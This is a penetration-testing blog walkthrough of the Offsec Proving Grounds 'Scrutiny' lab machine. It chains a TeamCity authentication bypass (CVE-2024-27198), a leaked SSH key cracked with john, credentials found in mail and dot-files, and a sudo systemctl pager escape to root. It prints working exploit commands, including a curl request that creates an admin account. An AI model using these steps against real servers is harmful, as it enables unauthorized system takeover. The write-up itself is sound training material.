---
layout: post
title: "Offsec Proving Grounds - Scrutiny Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-06-18
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2026-06-18-scrutiny/Pasted-image-20260618150416.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Scrutiny — Proving Grounds

**IP:** 192.168.139.91
**OS:** Linux (Ubuntu 20.04)
**Stack:** nginx 1.18.0 / JetBrains TeamCity 2023.05.4 / Postfix SMTP
**Vulnerability chain:** CVE-2024-27198 (TeamCity auth bypass) → leaked SSH key in build history → credential chain via internal mail and hidden files → sudo systemctl pager escape (CVE-2023-26604)

---

## 1. Overview

Scrutiny is a Linux box centred around a misconfigured JetBrains TeamCity instance. An authentication bypass vulnerability lets me create an admin account without credentials, which exposes a developer's leaked SSH key in the build history. From there the machine turns into a credential scavenger hunt — internal mail, hidden dot-files, and a final `sudo` pager escape to root. It's a satisfying chain that rewards methodical post-exploitation enumeration.

---

## 2. Reconnaissance

### 2.1 Port Scan

I ran AutoRecon against the target and pulled the key findings from the full nmap scan:

```bash
rustscan -a 192.168.139.91 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 25/tcp | SMTP | Postfix smtpd (domain: onlyrands.com) |
| 80/tcp | HTTP | nginx 1.18.0 |
| 443/tcp | — | closed |

### 2.2 Web Enumeration

Navigating to port 80 I landed on a company site for **OnlyRands**. The top-right menu linked to `teams.onlyrands.com`, so I added both domains to `/etc/hosts`:

```bash
echo "192.168.139.91 onlyrands.com teams.onlyrands.com" | sudo tee -a /etc/hosts
```

Browsing to `http://teams.onlyrands.com` revealed a **JetBrains TeamCity** login page. The version was displayed at the bottom of the form: **2023.05.4 (build 129421)**.

---

## 3. Vulnerability Identification

TeamCity 2023.05.4 is below the 2023.11.4 patch threshold for **CVE-2024-27198** — an authentication bypass in the `BaseController` class. When a request is made to a non-existent path with a `?jsp=` query parameter ending in `;.jsp`, TeamCity's auth filter is skipped but the REST API still processes the call. This allows unauthenticated creation of admin accounts.

Additionally, the internal Postfix mail server and git-based build system create a secondary attack surface — developers communicating credentials over internal mail and committing sensitive files.

---

## 4. Exploitation

### 4.1 CVE-2024-27198 — TeamCity Admin Account Creation

I used the yoryio PoC (no modifications needed) to create an admin account with the script's default credentials `root / rootie`:

```bash
git clone https://github.com/yoryio/CVE-2024-27198
cd CVE-2024-27198
python3 CVE-2024-27198.py -t http://teams.onlyrands.com
```

Alternatively, the bypass can be done manually with curl:

```bash
curl -s -X POST 'http://teams.onlyrands.com/idontexist?jsp=/app/rest/users;.jsp' \
  -H "Content-Type: application/json" \
  --data '{"username":"attacker","password":"Attack@1234","email":"attacker@test.com","roles":{"role":[{"roleId":"SYSTEM_ADMIN","scope":"g"}]}}'
```

I logged in at `http://teams.onlyrands.com/login.html` and was redirected to the project dashboard.

### 4.2 Leaked SSH Key in Build History

On the dashboard I reviewed the build queue and noticed Marco Tillman had one extra build queued. Expanding his pending changes, I found a commit labelled **"Oops"** — signed `marcot@onlyrands.com`. Clicking through to the diff revealed he had accidentally committed his `id_rsa` private key before deleting it in the same commit.

I copied the key contents from the diff, saved it locally, and cracked the passphrase:

```bash
chmod 600 id_rsa
ssh2john id_rsa > rsa.hash
john rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
# cracked: cheer
```

I SSH'd in as `marcot`:

```bash
ssh -i id_rsa marcot@192.168.139.91
# passphrase: cheer
```

Shell obtained as `uid=1012(marcot) gid=1004(freelancers)`. The MOTD noted **"You have mail."**

---

## 5. Post-Exploitation / Local Enumeration

I grabbed the local flag from `/srv/git/local.txt`:

```bash
cat /srv/git/local.txt
# 328b2dd66ac4cf8a215ded6f7b5093df
```

Then turned to the mail hint.

```bash
cat /var/mail/marcot
```

The first message was from a former colleague, Matthew Armstrong (`matthewa`), who disclosed his own credentials in plaintext:

> *"Dach, the imbecile, forgot to disable my access, so you can login using my account. The password is 'IdealismEngineAshen476'."*

He also mentioned leaving a **parting gift** for Marco's eyes only.

---

## 6. Privilege Escalation

### 6.1 marcot → matthewa

I switched to matthewa using the credentials from the mail:

```bash
su matthewa
# password: IdealismEngineAshen476
```

I grepped matthewa's home directory for the "parting gift":

```bash
grep -RI 'password' .
# ./.~: Dach's password is "RefriedScabbedWasting502". I saw it once when he had to use my terminal to check TeamCity's status.
```

### 6.2 matthewa → briand

Brian Dach (`briand`) is in the `administration` group. I switched using the recovered password:

```bash
su briand
# password: RefriedScabbedWasting502
```

### 6.3 briand → root (CVE-2023-26604 — systemctl pager escape)

Checking `sudo -l` for `briand`:

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/systemctl status teamcity-server.service
```

Systemd version 245 is below the 247 threshold for CVE-2023-26604 — it does not set `LESSSECURE=1` before invoking `less`, so the pager inherits root privileges. With the terminal window small enough that the output paginates, I ran:

```bash
sudo /usr/bin/systemctl status teamcity-server.service
# when less opens:
!sh
```

Root shell obtained.

---

## 7. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
onlyrands.com
root
dea754e4ab7cf2198bb54d211d0780a2

inet 192.168.139.91/24
```

![:img](:2026-06-18-scrutiny/Pasted-image-20260618161234.png)

---

## 8. What I Learned

**What worked:**

- Going straight to the build history after getting TeamCity admin access — the "Oops" commit was the intended path and easy to spot once inside
- Checking mail immediately after getting a shell — the MOTD hint made it obvious
- `grep -RI 'password' .` in home directories is fast and surprisingly effective against this kind of challenge

**What I got stuck on:**

- CVE-2023-42793 (the searchsploit result for 2023.05.x) didn't apply — the actual vulnerability was CVE-2024-27198. The version number on the login page pointed to the right CVE family once I searched specifically for 2023.05.4 rather than 2023.05.3
- The `systemctl status` pager escape only works if the terminal is small enough to trigger `less` — if the output fits on one screen, the pager never opens

**Key takeaway:**
TeamCity is a high-value target in any environment — admin access exposes build history, credentials, and repository contents. CVE-2024-27198 is reliable and the yoryio PoC works out of the box on this version.

---

## 9. References

- [CVE-2024-27198 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-27198)
- [yoryio/CVE-2024-27198 — GitHub PoC](https://github.com/yoryio/CVE-2024-27198)
- [HTB Blog — CVE-2024-27198 Explained](https://www.hackthebox.com/blog/cve-2024-27198-explained)
- [CVE-2023-26604 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-26604)
- [CVE-2023-26604 — Discoverer writeup (Saidov Maxim)](https://medium.com/@zenmoviefornotification/saidov-maxim-cve-2023-26604-c1232a526ba7)
- [systemctl — GTFOBins](https://gtfobins.github.io/gtfobins/systemctl/)
